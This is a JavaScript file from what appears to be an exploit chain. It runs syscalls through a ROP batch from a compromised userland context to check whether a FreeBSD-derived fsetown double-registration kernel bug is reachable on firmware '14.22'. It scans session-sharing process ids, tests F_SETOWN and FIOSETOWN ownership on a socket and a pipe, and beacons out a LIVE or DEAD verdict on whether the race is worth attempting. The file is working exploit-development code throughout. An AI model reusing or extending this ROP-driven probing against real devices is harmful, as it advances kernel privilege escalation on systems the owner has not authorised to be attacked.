// F-SIGIO reachability (finding-namedobj-groom-victim-sweep.md): decides whether the fsetown
// double-registration bug (missing FreeBSD r367588) is worth racing.
//   1. Session map: getsid(p) for p=1..SIO_SCAN_MAX -> which pids are visible / share OUR session.
//      The orphaned sigio's zero-write only fires when its owner process (same session) exits.
//   2. F_SETOWN / FIOSETOWN reachability on a socket and a pipe with owner = our pid, plus init (pid 1,
//      other session -> expect -1) as a negative control. fsetown accepts any pid whose p_session matches
//      ours (14.22 0x809399e0), so a same-session sibling owner follows from (1) + a working self owner.
// Everything runs in the poc_run ROP batch: poc_main cannot syscall on this payload (NATIVE_RETURN_ADDRESS).
// Runtime values (pid, fds) are patched into later calls via {forward}/{store_abs}. No errno (ret only).
// Benign: no setsid/setpgid. getpgrp(81)/getpgid(207)/setpgid(82) are nosys on 14.22 (SIGSYS) — never call.

const SIO_SYS = { getpid: 20, getppid: 39, getsid: 310, fcntl: 92, ioctl: 54, close: 6, socket: 97, pipe: 42 };
const SIO_F_GETOWN = 5, SIO_F_SETOWN = 6;
const SIO_FIOSETOWN = 0x8004667c, SIO_FIOGETOWN = 0x4004667b;
const SIO_SCAN_MAX = 320; // 0x18 words/call; ROP_LIMIT fits ~440 calls total

let sio = null;

function sio_sc(id, args) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

function poc_run() {
  const backing = native_context.stage.backing;
  const seq = [];
  const add = (c) => { seq.push(c); return seq.length; }; // == result slot index (slot 0 is the prepended getpid)
  const slots = {};

  const own_buf = malloc(8); write64(own_buf, 0n);       // FIOSETOWN arg: our pid (store_abs from getpid)
  const one_buf = malloc(8); write64(one_buf, 1n);       // FIOSETOWN arg: pid 1 (negative control)
  const zero_buf = malloc(8); write64(zero_buf, 0n);     // FIOSETOWN arg: 0 (clear owner)
  const get_bufs = {};

  const gp = sio_sc(SIO_SYS.getpid, []);
  const consumers_pid = [];                              // calls whose arg2 is our pid
  slots.pid = add(gp);
  slots.ppid = add(sio_sc(SIO_SYS.getppid, []));
  slots.sid = add(sio_sc(SIO_SYS.getsid, [0]));

  for (const [fdl, mk] of [['sock', () => sio_sc(SIO_SYS.socket, [2, 2, 0])], ['pipe', () => sio_sc(SIO_SYS.pipe, [])]]) {
    const prod = mk();
    prod.forward = [];
    slots[fdl] = add(prod);
    const fdcall = (c, label) => { prod.forward.push({ to: c, arg: 0 }); slots[`${fdl}.${label}`] = add(c); return c; };

    const fset_self = fdcall(sio_sc(SIO_SYS.fcntl, [0, SIO_F_SETOWN, 0]), 'fcntl.set.self');
    consumers_pid.push(fset_self);
    fdcall(sio_sc(SIO_SYS.fcntl, [0, SIO_F_GETOWN, 0]), 'fcntl.get.self');
    fdcall(sio_sc(SIO_SYS.fcntl, [0, SIO_F_SETOWN, 1]), 'fcntl.set.init');
    fdcall(sio_sc(SIO_SYS.fcntl, [0, SIO_F_GETOWN, 0]), 'fcntl.get.init');
    fdcall(sio_sc(SIO_SYS.ioctl, [0, SIO_FIOSETOWN, zero_buf]), 'ioctl.clear');
    fdcall(sio_sc(SIO_SYS.ioctl, [0, SIO_FIOSETOWN, own_buf]), 'ioctl.set.self');
    get_bufs[`${fdl}.self`] = malloc(8); write64(get_bufs[`${fdl}.self`], 0x7eadbeefn);
    fdcall(sio_sc(SIO_SYS.ioctl, [0, SIO_FIOGETOWN, get_bufs[`${fdl}.self`]]), 'ioctl.get.self');
    fdcall(sio_sc(SIO_SYS.ioctl, [0, SIO_FIOSETOWN, one_buf]), 'ioctl.set.init');
    fdcall(sio_sc(SIO_SYS.fcntl, [0, SIO_F_SETOWN, 0]), 'fcntl.clear');
    fdcall(sio_sc(SIO_SYS.close, [0]), 'close');
  }

  gp.forward = consumers_pid.map((c) => ({ to: c, arg: 2 }));
  gp.store_abs = [own_buf];

  slots.scan0 = seq.length + 1;
  for (let p = 1; p <= SIO_SCAN_MAX; p++) add(sio_sc(SIO_SYS.getsid, [p]));

  sio = { slots, get_off: Object.fromEntries(Object.entries(get_bufs).map(([k, v]) => [k, v - backing])) };
  return seq;
}

function sio_res(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!sio) { beacon('SIO', 'state missing'); flush_beacons(); return; }
  try {
    const s = sio.slots;
    const pid = sio_res(s.pid), ppid = sio_res(s.ppid), sid = sio_res(s.sid);
    beacon('SIO', `self pid=${pid} ppid=${ppid} sid=${sid} leader=${sid === pid}`);
    flush_beacons();

    const visible = [], same = [];
    let fail = 0;
    for (let p = 1; p <= SIO_SCAN_MAX; p++) {
      const v = sio_res(s.scan0 + p - 1);
      if (p === pid) continue;
      if (v >= 0) { visible.push(`${p}:${v}`); if (v === sid) same.push(p); } else fail++;
    }
    beacon('SIO', `scan 1..${SIO_SCAN_MAX} visible=${visible.length} hidden_or_absent=${fail} same_session=${same.length}`);
    flush_beacons();
    for (let i = 0; i < visible.length; i += 24) { beacon('SIO', 'vis ' + visible.slice(i, i + 24).join(' ')); flush_beacons(); }
    beacon('SIO', 'same ' + (same.length ? same.join(' ') : '(none)'));
    flush_beacons();

    let selfOk = false;
    for (const fdl of ['sock', 'pipe']) {
      const fd = sio_res(s[fdl]);
      const g = (k) => sio_res(s[`${fdl}.${k}`]);
      const fiog = stage_view.getInt32(sio.get_off[`${fdl}.self`], true);
      beacon('SIO', `${fdl} fd=${fd} fcntl.set.self=${g('fcntl.set.self')} get=${g('fcntl.get.self')} ` +
        `fcntl.set.init=${g('fcntl.set.init')} get=${g('fcntl.get.init')} ioctl.clear=${g('ioctl.clear')} ` +
        `ioctl.set.self=${g('ioctl.set.self')} ioctl.get=${g('ioctl.get.self')}->${fiog} ioctl.set.init=${g('ioctl.set.init')} ` +
        `clear=${g('fcntl.clear')} close=${g('close')}`);
      flush_beacons();
      if (fd >= 0 && (g('fcntl.set.self') === 0 || g('ioctl.set.self') === 0)) selfOk = true;
    }

    beacon('SIO', `VERDICT setown_self=${selfOk} same_session_siblings=${same.length} -> ` +
      (!selfOk ? 'F-SIGIO DEAD (F_SETOWN blocked)' : same.length ? 'F-SIGIO LIVE: need an on-demand exit of a same-session sibling' :
        'F-SIGIO fires only at own exit (dead)'));
    flush_beacons();
  } catch (e) {
    beacon('SIO', `EXC ${String((e && e.message) || e).slice(0, 120)}`);
    flush_beacons();
  }
}
